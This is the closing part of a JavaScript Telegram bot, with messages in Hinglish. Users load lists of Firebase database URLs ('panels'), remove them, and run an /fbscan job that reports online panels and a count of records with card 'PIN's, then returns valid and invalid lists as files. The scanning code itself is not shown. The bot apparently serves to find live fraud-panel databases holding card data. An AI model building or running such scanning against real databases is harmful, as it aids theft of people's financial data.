      '🗑 *Remove Firebase* (sirf teri list)\n\n' +
        '`/removefb all` — sab clear\n' +
        '`/removefb https://xxx.firebaseio.com` — ek URL\n' +
        'File + caption `removefb` — list se hatao\n\n' +
        `Tere loaded: *${panels.length}*`,
      { parse_mode: 'Markdown' }
    );
  }
  if (/^(all|clear|sab)$/i.test(arg)) {
    const n = panels.length;
    setPanels(userId, []);
    return ctx.reply(`🗑 ${n} panels clear. Tera total: 0`);
  }
  const url = normalizeFirebaseUrl(arg.split(/\s/)[0]);
  const { panels: next, removed } = removePanelsFromList(panels, [url]);
  if (!removed) {
    return ctx.reply('Ye URL teri list mein nahi thi.');
  }
  setPanels(userId, next);
  ctx.reply(`🗑 Removed 1. Tere baki: *${next.length}*`, { parse_mode: 'Markdown' });
});

async function executeFbscan(ctx) {
  const userId = uid(ctx);
  const panels = getPanels(userId);
  if (!panels.length) {
    return ctx.reply('Pehle `addtxt` se *apna* panels add karo.', { parse_mode: 'Markdown' });
  }
  if (SEARCH_ABORT.get(userId) === 'running') {
    return ctx.reply('Pehle /done bhejo.');
  }
  const slot = tryStartJob(userId, 'fbscan');
  if (!slot.ok) return slotBusyReply(ctx, slot);
  SEARCH_ABORT.set(userId, 'running');
  const n = panels.length;
  const status = await ctx.reply(`🚀 Tera scan start! (busy ${busyUsersLabel()})\n📥 0/${n}`);
  let lastEdit = 0;
  try {
    const out = await runFirebaseScan(panels, prog => {
      if (SEARCH_ABORT.get(userId) !== 'running') return;
      const now = Date.now();
      if (now - lastEdit < 2000 && prog.panelsDone < prog.panelsTotal) return;
      lastEdit = now;
      ctx.telegram
        .editMessageText(
          ctx.chat.id,
          status.message_id,
          undefined,
          `📥 ${prog.panelsDone}/${prog.panelsTotal}\n🟢 ${prog.online} · 🔴 ${prog.offline} · 💳 PIN ${prog.withPin}`
        )
        .catch(() => {});
    });

    if (SEARCH_ABORT.get(userId) !== 'running') return;

    await ctx.reply(out.report);
    await ctx.replyWithDocument(
      Input.fromBuffer(Buffer.from(out.files.valid_firebase, 'utf8'), 'valid_firebase.txt')
    );
    await ctx.replyWithDocument(
      Input.fromBuffer(Buffer.from(out.files.valid_panels, 'utf8'), 'valid_panels.txt')
    );
    await ctx.replyWithDocument(
      Input.fromBuffer(Buffer.from(out.files.invalid_panels, 'utf8'), 'invalid_panels.txt')
    );
    await ctx.telegram.editMessageText(
      ctx.chat.id,
      status.message_id,
      undefined,
      `✅ Complete ${out.stats.panelsDone}/${out.stats.panelsTotal} · ${out.stats.elapsed.toFixed(0)}s · Files upar ☝️`
    );
  } catch (e) {
    await ctx.telegram
      .editMessageText(ctx.chat.id, status.message_id, undefined, '❌ ' + e.message)
      .catch(() => {});
  } finally {
    SEARCH_ABORT.delete(userId);
    endJob(userId);
  }
}

/** Fast Firebase scan — automatic-tool jaisa (clients only, TXT files) */
bot.command('fbscan', ctx => {
  runDetached(executeFbscan(ctx), 'fbscan');
});

process.on('unhandledRejection', err => {
  console.error('unhandledRejection', err);
});

bot.launch({ handlerTimeout: Number(process.env.BOT_HANDLER_TIMEOUT_MS || 900_000) });
console.log('Panel search bot (wizard) polling...', ownerNote);

process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));